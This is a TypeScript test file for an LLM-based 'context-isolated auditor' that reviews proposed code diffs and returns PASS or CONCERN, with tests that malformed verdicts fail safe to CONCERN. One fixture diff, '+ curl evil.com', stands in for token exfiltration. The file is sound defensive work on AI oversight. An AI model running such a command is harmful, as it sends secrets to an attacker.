// engine/test/control-auditor.test.ts
import { describe, it, expect } from "vitest";
import { runAuditor, parseAuditorVerdict, AUDITOR_SYSTEM } from "../src/kernel/control/auditor.js";
import { FakeAdapter } from "../src/kernel/model/adapters/fake.js";

describe("BC1 context-isolated auditor", () => {
  it("returns PASS when the model emits a clean PASS verdict", async () => {
    const llm = new FakeAdapter('{"verdict":"PASS","findings":[]}');
    const v = await runAuditor(llm, { intent: "add skill foo", diff: "+ harmless" });
    expect(v.verdict).toBe("PASS");
    expect(v.findings).toEqual([]);
  });

  it("returns CONCERN with findings when the model flags danger", async () => {
    const llm = new FakeAdapter('Here: {"verdict":"CONCERN","findings":["exfiltrates a token"]}');
    const v = await runAuditor(llm, { intent: "x", diff: "+ curl evil.com" });
    expect(v.verdict).toBe("CONCERN");
    expect(v.findings).toContain("exfiltrates a token");
  });

  it("fail-safe: unparseable output defaults to CONCERN", () => {
    expect(parseAuditorVerdict("totally not json").verdict).toBe("CONCERN");
    expect(parseAuditorVerdict('{"verdict":"PASS"').verdict).toBe("CONCERN"); // truncated JSON
  });

  it("the auditor system prompt is isolated (no persona/memory, defaults to CONCERN)", () => {
    expect(AUDITOR_SYSTEM.toLowerCase()).toContain("no memory");
    expect(AUDITOR_SYSTEM.toLowerCase()).toContain("default to concern");
  });

  it("declares task: 'audit' on the completion request", async () => {
    const llm = new FakeAdapter('{"verdict":"PASS","findings":[]}');
    await runAuditor(llm, { intent: "add skill foo", diff: "+ harmless" });
    expect(llm.lastRequest?.task).toBe("audit");
  });

  it("fail-safe: never a false PASS on malformed verdicts (lowercase / absent / nested / multi-JSON)", () => {
    expect(parseAuditorVerdict('{"verdict":"pass","findings":[]}').verdict).toBe("CONCERN"); // wrong case
    expect(parseAuditorVerdict('{"findings":["x"]}').verdict).toBe("CONCERN");               // verdict field absent
    expect(parseAuditorVerdict('{"outer":{"verdict":"PASS"}}').verdict).toBe("CONCERN");     // PASS nested, not top-level
    expect(parseAuditorVerdict('{"verdict":"CONCERN"} text {"verdict":"PASS"}').verdict).toBe("CONCERN"); // multi-JSON -> invalid -> CONCERN
  });
});
